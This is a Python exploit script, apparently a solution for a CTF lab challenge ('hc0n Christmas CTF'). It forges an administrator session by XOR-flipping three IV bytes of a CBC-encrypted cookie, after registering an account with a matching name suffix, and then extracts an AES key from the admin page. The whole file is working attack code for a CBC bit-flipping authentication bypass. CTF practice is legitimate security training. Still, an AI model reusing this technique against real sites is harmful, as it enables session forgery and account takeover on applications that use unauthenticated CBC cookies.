#!/usr/bin/env python3
"""Obtain the hc0n AES key by changing the first block of a CBC cookie.

Use only against the hc0n Christmas CTF lab instance. The first block is
"user=" plus the first three bytes of the account name. Register an account
with the same suffix as the administrator, then change only those three bytes
by XORing the prepended IV.
"""

import argparse
import base64
import re
import secrets
import string
from urllib.parse import quote, unquote

import requests


def forge_cookie(cookie: str, chosen: str, admin: str) -> str:
    if len(chosen) != len(admin) or chosen[3:] != admin[3:]:
        raise ValueError("account names must have equal length and suffix")

    decoded = unquote(cookie)
    raw = bytearray(base64.b64decode(decoded + "=" * (-len(decoded) % 4)))
    if len(raw) < 16 or len(raw) % 8:
        raise ValueError("unexpected cookie length for an 8-byte CBC block")

    for index in range(3):
        raw[5 + index] ^= ord(chosen[index]) ^ ord(admin[index])
    return quote(base64.b64encode(raw).decode(), safe="")


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("ip", help="IP address of the hc0n Lab Machine")
    args = parser.parse_args()

    base = f"http://{args.ip}"
    robots = requests.get(f"{base}/robots.txt", timeout=10)
    robots.raise_for_status()
    match = re.search(r"#Administrator for / is:\s*(\S+)", robots.text)
    if not match:
        raise RuntimeError("administrator name was not found in robots.txt")
    admin = match.group(1)
    if len(admin) < 4:
        raise RuntimeError("administrator name is too short for this method")

    prefix = "".join(secrets.choice(string.ascii_lowercase) for _ in range(3))
    if prefix == admin[:3]:
        prefix = "zzz"
    chosen = prefix + admin[3:]
    password = secrets.token_urlsafe(18)

    session = requests.Session()
    response = session.post(
        f"{base}/register.php",
        data={"username": chosen, "password": password,
              "password_again": password},
        timeout=10,
    )
    response.raise_for_status()
    cookie = session.cookies.get("hcon")
    if not cookie:
        raise RuntimeError("registration did not return an hcon cookie")

    forged = forge_cookie(cookie, chosen, admin)
    page = requests.get(f"{base}/index.php", cookies={"hcon": forged}, timeout=10)
    page.raise_for_status()
    key = re.search(r"SecretKeySpec for the apk:\s*([^\s<]+)", page.text)
    if not key or f"logged in as {admin}" not in page.text:
        raise RuntimeError("forged cookie was not accepted as administrator")
    print(key.group(1))


if __name__ == "__main__":
    main()
